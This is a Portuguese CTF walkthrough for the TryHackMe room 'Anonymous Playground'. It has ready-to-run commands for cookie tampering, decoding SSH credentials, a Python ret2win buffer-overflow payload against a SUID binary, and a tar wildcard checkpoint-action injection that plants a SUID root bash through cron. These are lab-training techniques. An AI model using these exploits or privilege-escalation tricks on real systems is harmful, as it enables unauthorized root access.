# Anonymous Playground

Sala: [Anonymous Playground](https://tryhackme.com/room/anonymousplayground) · Challenge · Hard

Inicie a Lab Machine da sala e conecte sua Kali local à VPN. Substitua `<IP>` pelo endereço da máquina. O caminho encadeia um cookie de acesso, uma cifra de pares de letras, exploração de binário e uma tarefa de backup executada por root.

## 1. Página restrita e primeiro usuário

```bash
export IP=<IP>
nmap -Pn -sV -p22,80 "$IP"
curl -s "http://$IP/robots.txt"
```

O `robots.txt` aponta para um diretório não listado no menu. A página desse diretório define o cookie `access=denied`. Refaça a requisição com `access=granted`:

```bash
curl -sI "http://$IP/<DIRETORIO>/" | grep -i set-cookie
curl -s -b 'access=granted' "http://$IP/<DIRETORIO>/"
```

A resposta traz uma cadeia `USUARIO::SENHA` codificada em pares de letras. Cada par soma as posições alfabéticas das duas letras (`a=1`, `z=26`); depois de `z`, o resultado volta ao início do alfabeto. Por exemplo, `hE` soma 8+5=13, que corresponde a `m`. Na Kali, entre na pasta `categorias/exploracao-web-e-sistemas` deste repositório e execute o [decodificador auxiliar](scripts/anonymous_playground_cipher.py) sobre a cadeia encontrada:

```bash
python3 scripts/anonymous_playground_cipher.py '<CADEIA_DA_PAGINA>'
ssh <USUARIO_DECODIFICADO>@"$IP"
cat ~/flag.txt
```

O nome decodificado também aparece na página dos integrantes. Registre a primeira flag antes de avançar.

## 2. Binário SUID e segundo usuário

Na conta inicial, examine os arquivos e permissões do diretório pessoal:

```bash
ls -la ~
file ~/hacktheworld
ls -l ~/hacktheworld
objdump -d ~/hacktheworld | grep -A18 -E '<call_bash>|<main>'
```

O programa usa `gets()` sobre um buffer de 64 bytes e possui uma função que troca para o UID `1337` e chama `/bin/sh`. Confira em `/etc/passwd` qual usuário possui esse UID. A distância entre o início do buffer e o endereço de retorno salvo é **72 bytes**: 64 de buffer mais 8 do ponteiro de base. Um gadget `ret` antes da função corrige o alinhamento da pilha para a chamada a `system()`.

Confira no binário os endereços de `call_bash` e de um `ret` com `objdump` ou `gdb`; na versão da sala eles são `0x400657` e `0x40070f`. Crie o payload dentro da Lab Machine:

```bash
python3 - <<'PY' > /tmp/anonymous-payload
import struct
import sys

sys.stdout.buffer.write(
    b'A' * 72
    + struct.pack('<Q', 0x40070f)
    + struct.pack('<Q', 0x400657)
    + b'\n'
)
PY
(cat /tmp/anonymous-payload; cat) | ~/hacktheworld
id
cat /home/spooky/flag.txt
```

O `cat` final mantém a entrada padrão aberta para a shell gerada pelo binário. Se os endereços diferirem na instância, substitua-os pelos valores medidos localmente. A segunda flag está no diretório de `spooky`.

## 3. Backup do root

Com a shell do segundo usuário, consulte a tarefa periódica:

```bash
grep -n 'spooky\|tar' /etc/crontab
ls -ld /home/spooky
```

A tarefa de root executa `tar ... *` dentro de `/home/spooky`. Como o `*` expande os nomes de arquivos sem separador `--`, nomes começando por opções do GNU tar são interpretados como argumentos. Crie, apenas nessa pasta controlada pelo usuário, os nomes que ativam um checkpoint e executam um script temporário:

```bash
cd /home/spooky
printf '%s\n' 'cp /bin/bash /tmp/anonymous-rootbash' 'chmod 4755 /tmp/anonymous-rootbash' > shell.sh
chmod +x shell.sh
touch -- '--checkpoint=1'
touch -- '--checkpoint-action=exec=sh shell.sh'
```

Espere a próxima execução do cron e confira a cópia SUID do Bash:

```bash
ls -l /tmp/anonymous-rootbash
/tmp/anonymous-rootbash -p
id
cat /root/flag.txt
```

Depois de registrar a terceira flag, remova os arquivos de checkpoint e o script de `/home/spooky`, além da cópia em `/tmp`. Encerre a Lab Machine.

## Perguntas e respostas mascaradas

| Tarefa | # | Pergunta | Resposta mascarada |
| --- | --- | --- | --- |
| - | 1 | User 1 Flag | `918...` |
| - | 2 | User 2 Flag | `69e...` |
| - | 3 | Root Flag | `bc5...` |

## Arquivos auxiliares

- [anonymous_playground_cipher.py](scripts/anonymous_playground_cipher.py) — converte a cadeia `USUARIO::SENHA` da página restrita para o texto original.
